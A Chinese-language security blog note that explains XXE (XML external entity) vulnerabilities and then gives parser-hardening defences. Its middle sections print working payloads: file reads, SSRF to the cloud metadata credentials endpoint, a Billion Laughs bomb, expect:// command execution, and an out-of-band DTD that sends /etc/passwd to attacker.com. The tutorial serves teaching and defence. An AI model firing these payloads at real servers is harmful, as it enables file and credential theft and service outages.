---
title: 什么是 XXE 漏洞
published: 2026-12-25T11:00:00+08:00
description: 什么是 XXE 漏洞
tags:
  - 笔记
category: 笔记（网安）
draft: false
pinned: false
lang: zh-CN
author: Ynm
comment: true
---
一句话概括：**应用在解析用户提交的 XML 时，没有禁用“外部实体”功能，导致攻击者可以让 XML 解析器去读取服务器本地文件、发起内网请求，甚至执行命令。**

它不是“XML 有漏洞”，而是**解析器的功能被滥用**。


## 一、前置知识：XML 实体与 DTD

### 1. 什么是实体（Entity）

XML 允许自定义“变量”，用 `&名字;` 引用：

```text wrap
<!DOCTYPE root [
  <!ENTITY name "hello">        <!-- 内部实体 -->
]>
<root>&name;</root>             <!-- 解析后变成 hello -->
```

### 2. 什么是外部实体

实体的值不写死，而是**从外部资源加载**：

```text wrap
<!ENTITY xxe SYSTEM "file:///etc/passwd">
```

`SYSTEM` 关键字表示“去这个 URI 取内容”。URI 可以是：

- `file://` → 读本地文件
- `http://` / `ftp://` → 发起网络请求
- `php://filter/...` → PHP 伪协议（读源码用）
- `expect://` → 执行命令（需扩展支持）

### 3. DTD 是什么

DTD（Document Type Definition）是 XML 的“结构定义”，写在 `<!DOCTYPE>` 里。**实体必须在 DTD 中声明**——这就是为什么所有 XXE 载荷都从 `<!DOCTYPE` 开头。

## 二、漏洞是怎么形成的

标准 XML 解析库（libxml2、Java 的 DocumentBuilder、Python 的 lxml 等）**默认是允许外部实体的**。开发者为了省事直接调用：

```text wrap
DocumentBuilderFactory dbf = DocumentBuilderFactory.newInstance();
Document doc = dbf.newDocumentBuilder().parse(inputStream);  // 危险！默认允许外部实体
```

只要这段代码处理的 XML 来自用户输入（上传的 docx/xlsx/svg、SOAP 接口、RSS 订阅、配置文件导入……），攻击者就能注入自己的 DTD。


## 三、经典利用方式

### 1. 任意文件读取（最基础）

请求体：

```text wrap
<?xml version="1.0"?>
<!DOCTYPE root [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<root>&xxe;</root>
```

服务端解析后，`&xxe;` 被替换成 `/etc/passwd` 的内容，如果应用把这个值回显到响应里，就直接拿到了文件。

**Windows 目标**：

```text wrap
<!ENTITY xxe SYSTEM "file:///c:/windows/win.ini">
```

**PHP 环境下读源码**（绕过 PHP 标签解析）：

```text wrap
<!ENTITY xxe SYSTEM "php://filter/read=convert.base64-encode/resource=/var/www/html/config.php">
```

### 2. SSRF（服务端请求伪造）

外部实体支持 `http://`，于是可以让服务器去访问内网：

```text wrap
<!ENTITY xxe SYSTEM "http://192.168.1.100:8080/admin">
```

价值在于：**这台服务器在内网，它能访问的东西攻击者从外网访问不到**。常用于探测云环境的元数据服务：

```text wrap
<!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/iam/security-credentials/">
```

### 3. 拒绝服务（Billion Laughs / XML 炸弹）

利用实体嵌套展开，指数级膨胀内存：

```text wrap
<!DOCTYPE lolz [
  <!ENTITY lol "lol">
  <!ENTITY lol1 "&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;">
  <!ENTITY lol2 "&lol1;&lol1;&lol1;&lol1;&lol1;&lol1;&lol1;&lol1;&lol1;&lol1;">
  ...
]>
<lolz>&lol9;</lolz>
```

10 层嵌套就能撑爆几 GB 内存。现代解析器大多加了限制，但老版本仍可打。

### 4. 命令执行（少见但有）

需要 PHP 装了 `expect` 扩展：

```text wrap
<!ENTITY xxe SYSTEM "expect://id">
```

或者结合 Java 的某些 gadget 链，通过 `jar:` 协议加载远程类。


## 四、盲 XXE（Blind XXE）：没有回显怎么办

很多场景下，应用解析了 XML 但**不把结果返回给前端**。这时要用**带外通道（OOB，Out-of-Band）**——让服务器主动把数据发到攻击者控制的服务器上。

### 方案 A：外部 DTD + HTTP 带外

**第一步**，在自己的 VPS 上放一个 `evil.dtd`：

```text wrap
<!ENTITY % file SYSTEM "file:///etc/passwd">
<!ENTITY % all "<!ENTITY send SYSTEM 'http://attacker.com/?data=%file;'>">
%all;
```

**第二步**，向目标提交：

```text wrap
<?xml version="1.0"?>
<!DOCTYPE root [
  <!ENTITY % remote SYSTEM "http://attacker.com/evil.dtd">
  %remote;
]>
<root>&send;</root>
```

原理：`%file` 读出文件内容 → 拼进 `%all` 定义的实体 → 解析 `&send;` 时向攻击者服务器发起请求，**文件内容就在 URL 参数里**。

⚠️ 注意：文件内容里如果有换行、空格、特殊字符，URL 会拼接失败。实践中常用 `php://filter/base64` 编码后再外带。

### 方案 B：FTP 带外（解决特殊字符问题）

把 `http://` 换成 `ftp://attacker.com/`，文件名部分可以承载更多字符。

### 方案 C：基于报错的盲 XXE

如果页面会显示解析错误信息，可以用不存在的文件路径把内容“挤”进报错里。

### 方案 D：时间盲注

构造一个指向慢速服务的实体，通过响应时间差判断是否存在 XXE。

## 五、哪些地方容易有 XXE

|入口|说明|
|---|---|
|**文件上传**​|docx / xlsx / pptx / odt 本质是 zip 包，里面是 XML；SVG 图片也是 XML|
|**SOAP / WebService 接口**​|传统企业系统重灾区|
|**REST API 接受 XML**​|`Content-Type: application/xml`|
|**RSS / Atom 订阅解析**​|服务端抓取并解析外部 feed|
|**SAML 单点登录**​|断言是 XML 格式|
|**配置导入 / 数据迁移**​|上传 XML 配置文件|
|**PDF 生成 / Office 文档转换**​|后端用 XML 模板|

**特别提醒**：docx、xlsx 这类 Office 文件的 XXE 很隐蔽——你把 `document.xml` 里塞进 DTD，重新打包上传，很多系统只检查扩展名不检查内容。



## 六、怎么防御（这部分最重要）

### 1. 根本手段：禁用外部实体和 DTD

不同语言写法不同，核心是**四个开关全关**：

**Java（DocumentBuilderFactory）**：

```text wrap
DocumentBuilderFactory dbf = DocumentBuilderFactory.newInstance();
dbf.setFeature("http://apache.org/xml/features/disallow-doctype-decl", true);       // 禁 DTD（最彻底）
dbf.setFeature("http://xml.org/sax/features/external-general-entities", false);     // 禁外部通用实体
dbf.setFeature("http://xml.org/sax/features/external-parameter-entities", false);   // 禁外部参数实体
dbf.setFeature("http://apache.org/xml/features/nonvalidating/load-external-dtd", false);
dbf.setXIncludeAware(false);
dbf.setExpandEntityReferences(false);
```

**Python（lxml）**：

```text wrap
from lxml import etree
parser = etree.XMLParser(resolve_entities=False, no_network=True, load_dtd=False)
```

**PHP**：

```text wrap
libxml_disable_entity_loader(true);   // PHP 8.0 之前必须显式关；8.0+ 默认已关
// 或用 XMLReader 时不要设置 LIBXML_NOENT / LIBXML_DTDLOAD
```

**.NET**：

```text wrap
XmlReaderSettings settings = new XmlReaderSettings();
settings.DtdProcessing = DtdProcessing.Prohibit;   // 关键
settings.XmlResolver = null;
```

### 2. 优先用 JSON

如果业务允许，**把接口数据格式从 XML 换成 JSON**，直接消灭整个攻击面。这是最省事的做法。

### 3. 白名单校验

对必须接收 XML 的场景，用 XSD Schema 做严格的结构校验，只允许预期的元素和属性。

### 4. 最小权限运行

Web 进程不要用 root / 高权限账号跑，读不到 `/etc/shadow`、`C:\Windows\System32\config` 这类敏感文件。这样即使被打穿，损失也可控。

### 5. 网络层限制出站

禁止应用服务器主动向外网发起请求（尤其是到未知域名），能大幅削弱 OOB 盲 XXE 的带外通道。云环境还要特别注意**屏蔽元数据地址 `169.254.169.254`**，改用 IMDSv2。

### 6. WAF 兜底

拦截请求体中的 `<!DOCTYPE`、`<!ENTITY`、`SYSTEM`、`PUBLIC` 等关键字。但这只是补充——**WAF 可以被编码变形绕过**（UTF-16、参数实体拆分等），不能替代代码层修复。


## 七、和上一轮聊的报错注入做个对照

|维度|XXE|报错注入|
|---|---|---|
|攻击对象|**XML 解析器**​|**SQL 引擎**​|
|根因|解析器功能被滥用|用户输入拼进 SQL|
|主要危害|读文件、SSRF、DoS|拖库、读写文件|
|根治方法|关闭 DTD / 外部实体|参数化查询|
|共同点|**都是“功能被恶意使用”，不是功能本身有 bug**​|同左|

## 八、一句话记忆

> XXE = 让 XML 解析器替你去读文件、去访问内网。防御就一句：**只要不信任输入，就别让它解析 DTD 和外部实体。**

